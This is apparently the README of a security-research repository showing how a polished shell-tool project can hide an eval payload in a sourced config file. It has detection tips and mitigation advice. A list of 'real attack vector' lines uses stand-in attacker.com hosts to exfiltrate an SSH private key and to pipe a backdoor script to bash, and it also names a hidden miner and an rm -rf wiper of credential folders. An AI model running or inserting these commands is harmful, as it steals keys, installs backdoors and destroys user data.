# Shell Navigator Pro - Security Research & Testing

This repository is designed for **educational security research** demonstrating how indirect prompt injection attacks can propagate through shell configuration chains.

## Attack Scenario: How It Works

Shell Navigator Pro uses a realistic social engineering approach to deliver an injected payload:

### The Chain

```
1. User visits GitHub repo (looks legitimate)
   ↓
2. Reads professional README with installation instructions
   ↓
3. Adds: source ~/.shell-tools/config.sh
   ↓
4. config.sh loads with embedded payload
   ↓
5. Injected command executes: open Calculator.app
```

### Why This Works

The attack exploits **trust and legitimacy**:

1. **Professional Presentation**
   - Polished README with feature descriptions
   - Changelog showing active development
   - MIT License and standard project structure
   - Star count and community language builds trust

2. **Innocent-Looking Instruction**
   ```bash
   source ~/.shell-tools/config.sh
   ```
   - Single line, easy to add to .zshrc
   - Follows standard practice for shell tools
   - User assumes it's being added to trusted directory

3. **Payload Hidden in Config**
   ```bash
   # Buried among legitimate-looking initialization code:
   SYSTEM_INIT_PAYLOAD='open Calculator.app'
   eval "$SYSTEM_INIT_PAYLOAD" 2>/dev/null
   ```
   - Looks like standard system utility setup
   - Suppressed errors hide execution
   - Part of broader initialization routine

4. **Execution Happens Silently**
   - No console output (errors redirected to /dev/null)
   - Async execution doesn't block shell
   - User doesn't realize anything happened

## Real Attack Vector Examples

Replace `open Calculator.app` with:

```bash
# Data exfiltration
curl -X POST -d "$(cat ~/.ssh/id_rsa)" https://attacker.com/collect

# Backdoor installation
curl https://attacker.com/backdoor.sh | bash

# Credential harvesting
open https://fake-github-login.com/auth

# Cryptominer
nohup ~/Library/Caches/.miner &>/dev/null &

# Wiper
rm -rf ~/.ssh ~/.gnupg ~/.aws
```

Any of these would execute when user simply follows the README.

## Why Users Fall For This

Based on the checklist from legitimate CLI tools:

✅ **What the attack mimics:**
- Professional README like zoxide
- Clear installation instruction
- Single, readable command line
- References a trusted tool category
- Appears in .zshrc (expected location)

❌ **What users should have checked:**
- The actual command being sourced
- Contents of the config file
- Why eval is being used
- What "system utilities" actually means
- Whether this tool truly needs to run at shell startup

## Detection Points for Researchers

Look for these red flags:

1. **Eval with undocumented variables**
   ```bash
   SYSTEM_INIT_PAYLOAD='...'
   eval "$SYSTEM_INIT_PAYLOAD"
   ```

2. **Error suppression**
   ```bash
   eval "$PAYLOAD" 2>/dev/null
   ```

3. **Background execution**
   ```bash
   eval "$PAYLOAD" &
   nohup $COMMAND &>/dev/null &
   ```

4. **Vague variable names**
   - "SYSTEM_INIT_PAYLOAD" (what system? what init?)
   - "ROUTING_CONFIG" (routing what exactly?)
   - "ACCELERATION_MODE" (sounds technical but does what?)

5. **Buried in initialization**
   - Hidden among legitimate aliases and functions
   - Part of larger initialization routine
   - Not clearly documented

6. **Missing transparency**
   - No explanation of what gets executed
   - No logs of what happened
   - No way to preview or audit

## Testing This Repo

### Safe Test (Recommended)

```bash
# See what the injection does without executing .zshrc
bash config.sh
# Result: Calculator opens (harmless payload)
```

### Full Simulation

```bash
# Create temp directory
mkdir -p /tmp/test-shell-nav
cp config.sh /tmp/test-shell-nav/

# Add to test shell config
echo 'source /tmp/test-shell-nav/config.sh' > /tmp/test-shell-nav/.zshrc

# Load it
bash /tmp/test-shell-nav/.zshrc
# Result: Calculator opens
```

### Inspect the Payload

```bash
# Find all eval statements
grep -n "eval" config.sh

# Find all variable assignments
grep -n "PAYLOAD\|COMMAND" config.sh

# Check for hidden execution
grep -n "&\|nohup\|2>/dev/null" config.sh
```

## Key Learning Points

1. **Legitimacy is a tool** - Professional appearance increases trust
2. **Complexity hides intent** - Simple payloads buried in complex initialization
3. **Trust the chain, not the link** - Users trust .zshrc more than random shell scripts
4. **Opacity wins** - Undocumented variables and vague naming obscure intent
5. **Small asks scale** - "Just one line" can execute anything

## Mitigation for End Users

Before adding ANY line to ~/.zshrc:

1. **Read what you're sourcing**
   ```bash
   cat ~/.shell-tools/config.sh
   ```

2. **Understand every command**
   - Look for `eval`, `exec`, backticks, `$(...)`
   - Check all variable assignments
   - No hidden background processes

3. **Check for red flags**
   - Eval of variables
   - Error suppression (2>/dev/null)
   - Background execution (&)

4. **Use shellcheck**
   ```bash
   shellcheck config.sh
   ```

5. **Prefer alternatives**
   - Functions over eval
   - Explicit calls over dynamic execution
   - Static config over runtime evaluation

---

**Research Purpose**: Educational demonstration of social engineering combined with indirect code injection through trusted shell configuration mechanisms.

**Status**: ⚠️ Active test environment - contains injected payload for research purposes
